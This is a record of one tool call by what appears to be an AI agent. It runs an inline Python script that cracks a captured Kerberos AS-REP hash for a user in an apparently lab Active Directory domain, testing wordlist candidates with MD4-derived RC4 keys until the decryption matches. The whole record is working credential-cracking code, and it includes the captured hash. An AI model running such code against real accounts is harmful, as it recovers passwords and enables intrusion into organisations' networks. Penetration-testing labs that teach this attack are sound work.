# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport time, sys\nfrom Crypto.Hash import MD4\nfrom Crypto.Cipher import ARC4\nH='$krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOCAL:a491346c9edfc326c1bd67b16e81bbe7$b593e4f2e87b28335d633b0ad4b16c6631cae83550cd9e9c597be0ab70790dd2e123c8598ac87dceb84fa08b657dd0918473b83b7050d0346f04ece028aa2656a8ffc1872908955f3c2c8f43d981c7ea325c6c3f7a4751f3caecfe5632830785ccaf3a6adbd088ce5a5e78936b5e39e7963fcb38c3e33e8c62a067e8f5dfcc517ccf5527eb9cc2d404d0e6fc2e76cd55772910b72c65c5f8f69ae0036674d39072e9078f0ec79af5b618be39d995ad03ec669905976bc8afba132cd82df085f5c660386699cd589457da7ad88a550829b3e95ad3c0089a394dbc5481155a1467f28ae2c0a46c7b4a64d441bc3eb813e4ab8a64cf5ba5057a948161139e19ed2402afc882e928'\np=H.split('$'); ct=bytes.fromhex(p[4])\nfound=None; n=0; t0=time.time()\nwith open('/tmp/rk.tmp','rb') as f:\n    for line in f:\n        pw=line.rstrip(b'\\r\\n')\n        if not pw: continue\n        h=MD4.new(); h.update(pw.decode('latin-1').encode('utf-16le'))\n        pt=ARC4.new(h.digest()).decrypt(ct)\n        n+=1\n        if pt[0]==0x79 and pt[1]==0x81:\n            found=pw.decode('latin-1'); print('HIT at', n, repr(found)); break\n        if n % 2000000 == 0:\n            print('progress', n, f'{time.time()-t0:.1f}s', flush=True)\nprint('done', n, f'{time.time()-t0:.1f}s', 'found=', found)\nPY","timeout":600},"identifier":"crack_asrep_rockyou"}
```

